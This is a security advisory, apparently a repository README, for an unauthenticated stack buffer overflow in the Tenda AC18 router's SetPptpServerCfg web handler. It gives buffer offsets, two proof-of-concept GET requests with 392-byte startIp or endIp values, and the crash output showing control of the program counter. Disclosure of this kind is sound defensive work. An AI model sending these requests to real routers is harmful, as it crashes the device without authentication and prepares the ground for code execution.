# Tenda AC18 — Pre-Authentication Stack Buffer Overflow in `SetPptpServerCfg` (`startIp` / `endIp`)

| Field | Value |
|---|---|
| **Product** | Tenda AC18 (AC1900 wireless router) |
| **Firmware** | V15.03.05.19(6318) |
| **Platform** | ARM32 little-endian, uClibc |
| **Vulnerability class** | CWE-121 — Stack-based Buffer Overflow |
| **Related weakness** | CWE-306 — Missing Authentication for Critical Function |
| **CVSS v3.1** | `CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:N/I:H/A:H` = **8.1 (High)** |
| **Authentication required** | None |
| **Attack vector** | Adjacent network (HTTP management interface) |
| **Impact** | Saved return address control (`pc = 0x41414140`) and denial of service of the root httpd |
| **Status** | Confirmed (vendor httpd under qemu-arm-static) |
| **CVE ID** | *Queued — same-product batch rule (one AC18 entry per day); VulDB rate limit* |
| **Disclosure** | Public advisory (this repository) |

> **Batch note.** This is the fourth Tenda AC18 entry in the queue (CVE21–CVE24).
> Per the 2026-12-02 batch rule only one entry per product per day may be submitted,
> so this one waits for its slot.

---

## 0. Repository layout

| Path | Content |
|---|---|
| `README.md` | This advisory |
| `poc/setpptpserver_overflow.py` | Sends the control and overflow requests |
| `evidence/terminal-setpptpserver.png` | Terminal capture of control / boundary / trigger |

---

## 1. Summary

`/goform/SetPptpServerCfg/x.jpg` is reachable without a session cookie.
`formSetPPTPServer` (`0xb713c`) parses `startIp` and `endIp` with the `sscanf` pair at
`0xb74a8` / `0xb74ec` into a **384-byte** stack buffer. A value of 384 bytes already
reaches the saved frame (`SIGSEGV`, `si_addr=NULL`); 392 bytes sets the saved return
address to `0x41414140`, i.e. saved-PC control. Either parameter is sufficient
(`startIp`-only and `endIp`-only both crash). `httpd` has no stack canary.

## 2. Affected components

| Item | Value |
|---|---|
| Handler | `formSetPPTPServer` (`0xb713c`) |
| Parse | `sscanf` (`0xb74a8`, `0xb74ec`), destinations around `fp-0x1a4` |
| Buffer | 384-byte stack buffer; saved `lr` reachable at 392 bytes |

## 3. Proof of concept

```
GET /goform/SetPptpServerCfg/x.jpg?startIp=<392 bytes>&endIp=192.168.0.20
GET /goform/SetPptpServerCfg/x.jpg?startIp=192.168.0.10&endIp=<392 bytes>
```

Observed (vendor httpd, qemu-arm-static):

```
control    192.168.0.10   http=200  alive=yes
boundary   A*384          http=200  alive=no   si_addr=NULL
trigger    A*392          http=200  alive=no   si_addr=0x41414140
```

## 4. Impact

- Unauthenticated stack corruption in the root web server.
- Saved return address / program counter control (`0x41414140`).
- Denial of service of the management plane.
- No ROP chain or code execution was constructed.

## 5. Mitigation

- Restrict the management interface to a trusted LAN.
- Vendor fix pending: bound the `sscanf` conversions (width limits), validate the
  address format, and require authentication for `SetPptpServerCfg`.

## 6. Evidence and limitations

- Dynamic: control / boundary / trigger runs on the vendor `httpd`.
- Not exercised: physical hardware, WAN-side reachability, ROP beyond the marker PC.

## 7. Timeline

- 2026-12-02 — reproduced; advisory prepared.

## 8. Credit

Liu Puzhennan (@qwq-nm), Chen Hui.

## 9. License

MIT — see `LICENSE`.

## Figures

![Figure 1](evidence/terminal-setpptpserver.png)

*Figure 1 — control alive; 384 reaches the saved frame; 392 sets pc=0x41414140.*

![Figure 2](evidence/vendor-01-product-page.png)

*Figure 2 — Tenda official page (Tenda官网-AC18产品页-型号AC18).*

![Figure 3](evidence/vendor-02-download-center.png)

*Figure 3 — Tenda official page (Tenda官网-下载中心-搜索AC18-版本V15).*

![Figure 4](evidence/vendor-03-firmware-detail.png)

*Figure 4 — Tenda official page (Tenda官网-AC18下载详情页-版本V15).*

